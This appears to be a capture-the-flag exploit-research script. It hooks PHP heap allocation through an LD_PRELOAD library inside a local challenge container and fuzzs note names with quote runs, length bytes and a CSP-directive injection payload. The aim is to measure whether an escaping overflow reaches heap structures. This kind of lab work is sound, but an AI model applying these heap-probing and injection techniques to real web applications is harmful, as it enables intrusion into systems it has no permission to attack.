#!/usr/bin/env python3
from __future__ import annotations

import collections
import importlib.util
import json
import re
import subprocess
import time
import urllib.error
import urllib.parse
import urllib.request
from pathlib import Path


ROOT = Path(__file__).resolve().parent
WORK = ROOT / "work"
JSON_OUT = ROOT / "91_return_array_carrier_reachability.json"
TEXT_OUT = ROOT / "91_return_array_carrier_reachability.out"
PRELOAD_C = WORK / "91_return_array_carrier_reachability.c"
PRELOAD_SO = WORK / "91_return_array_carrier_reachability.so"
REMOTE_LOG = "/tmp/codex91_arraycarrier.log"
CONTAINER = "xdd-codex08-arraycarrier"
BASE = "http://127.0.0.1:28080"


def load(name: str, file: str):
    spec = importlib.util.spec_from_file_location(name, ROOT / file)
    if spec is None or spec.loader is None:
        raise RuntimeError(f"cannot load {file}")
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    return mod


probe72 = load("probe72_for_91", "72_ldpreload_folio_alloc_logger.py")


C_SOURCE = r'''
#define _GNU_SOURCE
#include <dlfcn.h>
#include <fcntl.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/syscall.h>
#include <unistd.h>

static __thread int guard;
static int log_fd = -2;
static void *folio_name_ptr;
static int folio_alloc_idx;

static int get_log_fd(void) {
    if (log_fd != -2) return log_fd;
    const char *path = getenv("CODEX91_LOG");
    if (!path || !*path) path = "/tmp/codex91_arraycarrier.log";
    log_fd = syscall(SYS_open, path, O_WRONLY | O_CREAT | O_APPEND, 0666);
    return log_fd;
}

static const char *base_name(const char *s) {
    if (!s) return "?";
    const char *p = strrchr(s, '/');
    return p ? p + 1 : s;
}

static int is_folio_caller(void *caller) {
    Dl_info info;
    memset(&info, 0, sizeof(info));
    if (caller) dladdr(caller, &info);
    return info.dli_fname && strstr(base_name(info.dli_fname), "folio.so");
}

static void write_line(const char *line) {
    int fd = get_log_fd();
    if (fd >= 0 && line) syscall(SYS_write, fd, line, strlen(line));
}

static uint64_t load_u64(const unsigned char *p) {
    uint64_t v = 0;
    memcpy(&v, p, sizeof(v));
    return v;
}

static uint32_t load_u32(const unsigned char *p) {
    uint32_t v = 0;
    memcpy(&v, p, sizeof(v));
    return v;
}

void *_emalloc(size_t size) {
    static void *(*real_fn)(size_t);
    if (!real_fn) real_fn = dlsym(RTLD_NEXT, "_emalloc");
    void *ret = real_fn ? real_fn(size) : NULL;
    if (!guard) {
        guard = 1;
        if (is_folio_caller(__builtin_return_address(0))) {
            if (folio_alloc_idx >= 3) folio_alloc_idx = 0;
            if (folio_alloc_idx == 0) {
                folio_name_ptr = ret;
                char line[256];
                snprintf(line, sizeof(line), "kind=folio_first size=%zu ptr=%p\n", size, ret);
                write_line(line);
            }
            folio_alloc_idx++;
        }
        guard = 0;
    }
    return ret;
}

void *add_assoc_str_ex(void *arg, const char *key, size_t key_len, void *str) {
    static void *(*real_fn)(void *, const char *, size_t, void *);
    if (!real_fn) real_fn = dlsym(RTLD_NEXT, "add_assoc_str_ex");
    if (!guard) {
        guard = 1;
        char keybuf[64];
        size_t kn = key_len < sizeof(keybuf) - 1 ? key_len : sizeof(keybuf) - 1;
        if (key && kn) memcpy(keybuf, key, kn);
        keybuf[kn] = 0;

        void *ht = NULL;
        uint32_t arg_type = 0;
        if (arg) {
            ht = (void *)(uintptr_t)load_u64((const unsigned char *)arg);
            arg_type = load_u32((const unsigned char *)arg + 8);
        }
        long arg_delta = folio_name_ptr ? (long)((char *)arg - (char *)folio_name_ptr) : 0;
        long ht_delta = (folio_name_ptr && ht) ? (long)((char *)ht - (char *)folio_name_ptr) : 0;
        long str_delta = folio_name_ptr ? (long)((char *)str - (char *)folio_name_ptr) : 0;
        char line[1024];
        snprintf(
            line,
            sizeof(line),
            "kind=assoc key=%s arg=%p arg_delta=%ld arg_type=0x%08x ht=%p ht_delta=%ld str=%p str_delta=%ld\n",
            keybuf,
            arg,
            arg_delta,
            arg_type,
            ht,
            ht_delta,
            str,
            str_delta
        );
        write_line(line);
        guard = 0;
    }
    return real_fn ? real_fn(arg, key, key_len, str) : NULL;
}
'''


ASSOC_RE = re.compile(
    r"kind=assoc key=(?P<key>\S+) arg=(?P<arg>\S+) arg_delta=(?P<arg_delta>-?\d+) "
    r"arg_type=0x(?P<arg_type>[0-9a-fA-F]+) ht=(?P<ht>\S+) ht_delta=(?P<ht_delta>-?\d+) "
    r"str=(?P<str>\S+) str_delta=(?P<str_delta>-?\d+)"
)
FOLIO_RE = re.compile(r"kind=folio_first size=(?P<size>\d+) ptr=(?P<ptr>\S+)")


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


OPENER = urllib.request.build_opener(NoRedirect)


def run(cmd: list[str], timeout: int = 60) -> subprocess.CompletedProcess[str]:
    return subprocess.run(cmd, cwd=str(ROOT.parents[2]), stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True, timeout=timeout)


def compile_preload() -> dict:
    WORK.mkdir(exist_ok=True)
    PRELOAD_C.write_text(C_SOURCE)
    p = run(
        [
            "/Users/jeromequeck/CTF/sandbox/box",
            str(ROOT),
            "bash",
            "-lc",
            "gcc -shared -fPIC -O2 -Wall -Wextra -o work/91_return_array_carrier_reachability.so work/91_return_array_carrier_reachability.c -ldl",
        ],
        timeout=60,
    )
    if p.returncode != 0 or not PRELOAD_SO.exists():
        raise RuntimeError(f"compile failed\nstdout={p.stdout}\nstderr={p.stderr}")
    return {"stdout": p.stdout, "stderr": p.stderr, "so_size": PRELOAD_SO.stat().st_size}


def req(path: str, data: bytes | None = None, headers: dict[str, str] | None = None, timeout: int = 8) -> tuple[int, dict, bytes]:
    request = urllib.request.Request(BASE + path, data=data, headers=headers or {})
    try:
        with OPENER.open(request, timeout=timeout) as res:
            return res.status, dict(res.headers), res.read(1_000_000)
    except urllib.error.HTTPError as exc:
        return exc.code, dict(exc.headers), exc.read(1_000_000)
    except Exception as exc:
        return 0, {"X-Codex-Error": type(exc).__name__ + ":" + str(exc)}, b""


def docker_exec(script: str, timeout: int = 20) -> subprocess.CompletedProcess[str]:
    return run(["docker", "exec", CONTAINER, "bash", "-lc", script], timeout=timeout)


def start_stack() -> dict:
    for name in [CONTAINER, "xdd-codex08-local"]:
        subprocess.run(["docker", "rm", "-f", name], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    p = run(
        [
            "docker",
            "run",
            "-d",
            "--name",
            CONTAINER,
            "--platform",
            "linux/amd64",
            "-v",
            f"{PRELOAD_SO}:/tmp/codex91_preload.so:ro",
            "-e",
            "LD_PRELOAD=/tmp/codex91_preload.so",
            "-e",
            f"CODEX91_LOG={REMOTE_LOG}",
            "-e",
            "PRIVATE_RECEIPT=NHNC{codex08_local_receipt_arraycarrier}",
            "-e",
            "STAMP_DIFFICULTY=1",
            "-p",
            "28080:8080",
            "-p",
            "28081:8081",
            probe72.IMAGE,
        ],
        timeout=40,
    )
    if p.returncode != 0:
        raise RuntimeError(f"docker run failed\nstdout={p.stdout}\nstderr={p.stderr}")
    for _ in range(80):
        status, _headers, _body = req("/")
        if status == 200:
            return {"container_id": p.stdout.strip()}
        time.sleep(0.2)
    logs = run(["docker", "logs", CONTAINER], timeout=20)
    raise RuntimeError(f"stack not ready\nstdout={p.stdout}\nstderr={p.stderr}\nlogs={logs.stdout}\nlogerr={logs.stderr}")


def stop_stack() -> None:
    subprocess.run(["docker", "rm", "-f", CONTAINER], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)


def create_note(name: bytes, slot: str) -> str:
    body = b"&".join(
        [
            b"name=" + urllib.parse.quote_from_bytes(name).encode(),
            b"memo=",
            b"slot=" + urllib.parse.quote(slot).encode(),
        ]
    )
    status, headers, body_bytes = req("/draft.php", body, {"Content-Type": "application/x-www-form-urlencoded"})
    loc = headers.get("Location", "")
    if status != 303 or "id=" not in loc:
        raise RuntimeError(f"draft failed status={status} loc={loc!r} body={body_bytes[:200]!r}")
    return loc


def log_size() -> int:
    p = docker_exec(f"stat -c%s {REMOTE_LOG} 2>/dev/null || echo 0", timeout=10)
    try:
        return int((p.stdout.strip().splitlines() or ["0"])[-1])
    except ValueError:
        return 0


def log_from(offset: int) -> str:
    p = docker_exec(
        f"sz=$(stat -c%s {REMOTE_LOG} 2>/dev/null || echo 0); "
        f"if [ \"$sz\" -ge {offset} ]; then tail -c +{offset + 1} {REMOTE_LOG}; else cat {REMOTE_LOG}; fi",
        timeout=20,
    )
    return p.stdout


def escaped_len(data: bytes) -> int:
    total = 0
    for b in data:
        if b == ord("&"):
            total += 5
        elif b in (ord("<"), ord(">")):
            total += 4
        elif b in (ord('"'), ord("'")):
            total += 6
        else:
            total += 1
    return total


def cases() -> list[tuple[str, bytes]]:
    out = []
    for q in range(0, 521, 16):
        out.append((f"q{q:03d}", b"'" * q))
    for q in range(0, 519, 32):
        out.append((f"q{q:03d}_len1800", b"'" * q + (0x1800).to_bytes(2, "little")))
    out.extend(
        [
            ("known_raw", b"''''" + (0x1800).to_bytes(2, "little")),
            ("q032_directive", b"'" * 32 + b"A; script-src-elem data:; x"),
            ("q052_directive", b"'" * 52 + b"A; script-src-elem data:; x"),
            ("q224_crashband", b"'" * 224 + (0x1800).to_bytes(2, "little")),
            ("q512_max", b"'" * 512),
            ("q518_maxlen", b"'" * 518 + (0x1800).to_bytes(2, "little")),
        ]
    )
    seen = set()
    dedup = []
    for label, name in out:
        if name in seen:
            continue
        seen.add(name)
        dedup.append((label, name))
    return dedup


def parse(raw: str) -> dict:
    folios = []
    assocs = []
    for line in raw.splitlines():
        m = FOLIO_RE.search(line)
        if m:
            folios.append({"size": int(m.group("size")), "ptr": m.group("ptr")})
        m = ASSOC_RE.search(line)
        if m:
            d = m.groupdict()
            assocs.append(
                {
                    "key": d["key"],
                    "arg": d["arg"],
                    "arg_delta": int(d["arg_delta"]),
                    "arg_type": int(d["arg_type"], 16),
                    "ht": d["ht"],
                    "ht_delta": int(d["ht_delta"]),
                    "str": d["str"],
                    "str_delta": int(d["str_delta"]),
                }
            )
    return {"raw_line_count": len(raw.splitlines()), "folios": folios, "assocs": assocs}


def in_span(delta: int, escaped: int) -> bool:
    return 24 <= delta <= escaped + 24


def main() -> int:
    probe72.ensure_dist_and_image()
    compile_info = compile_preload()
    start_info = start_stack()
    results = []
    try:
        for idx, (label, name) in enumerate(cases()):
            loc = create_note(name, f"codex91-{idx:03d}")
            offset = log_size()
            status, headers, body = req(loc + "&" + urllib.parse.urlencode({"carry": "C91"}), timeout=6)
            time.sleep(0.03)
            raw = log_from(offset)
            log_path = WORK / f"91_arraycarrier_{idx:03d}_{label}.log"
            log_path.write_text(raw)
            parsed = parse(raw)
            escaped = escaped_len(name)
            assocs = parsed["assocs"]
            reachable_arg = [a for a in assocs if in_span(a["arg_delta"], escaped)]
            reachable_ht = [a for a in assocs if in_span(a["ht_delta"], escaped)]
            csp = headers.get("Content-Security-Policy", "")
            results.append(
                {
                    "label": label,
                    "name_len": len(name),
                    "escaped_len": escaped,
                    "status": status,
                    "error": headers.get("X-Codex-Error"),
                    "body_len": len(body),
                    "normal_nonce": bool(re.search(r"script-src 'nonce-[0-9a-f]{32}'", csp)),
                    "folio": parsed["folios"],
                    "assocs": assocs,
                    "reachable_arg": reachable_arg,
                    "reachable_ht": reachable_ht,
                    "raw_line_count": parsed["raw_line_count"],
                    "log_path": str(log_path.relative_to(ROOT)),
                }
            )
    finally:
        stop_stack()

    reachable = [r for r in results if r["reachable_arg"] or r["reachable_ht"]]
    missing_assoc = [r for r in results if r["status"] == 200 and not r["assocs"]]
    closest = []
    for r in results:
        for a in r["assocs"]:
            closest.append((abs(a["arg_delta"] - 24), r["label"], r["escaped_len"], "arg", a["arg_delta"], a))
            closest.append((abs(a["ht_delta"] - 24), r["label"], r["escaped_len"], "ht", a["ht_delta"], a))
    closest.sort(key=lambda x: x[0])
    summary = {
        "compile": compile_info,
        "start": start_info,
        "case_count": len(results),
        "status_counts": dict(collections.Counter(str(r["status"]) for r in results)),
        "reachable_case_count": len(reachable),
        "missing_assoc_count": len(missing_assoc),
        "reachable_cases": reachable,
        "missing_assoc": missing_assoc,
        "results": results,
    }
    JSON_OUT.write_text(json.dumps(summary, indent=2, sort_keys=True))
    lines = [
        "# return array carrier reachability",
        f"case_count={len(results)} status_counts={summary['status_counts']} reachable_case_count={len(reachable)} missing_assoc_count={len(missing_assoc)}",
        "closest=" + json.dumps(
            [
                {
                    "label": label,
                    "escaped_len": esc,
                    "kind": kind,
                    "delta": delta,
                    "key": assoc["key"],
                    "arg_type": assoc["arg_type"],
                }
                for _dist, label, esc, kind, delta, assoc in closest[:20]
            ]
        ),
    ]
    if reachable:
        lines.append("reachable_cases=" + json.dumps(reachable[:10], sort_keys=True))
    TEXT_OUT.write_text("\n".join(lines) + "\n")
    print(TEXT_OUT.read_text())
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
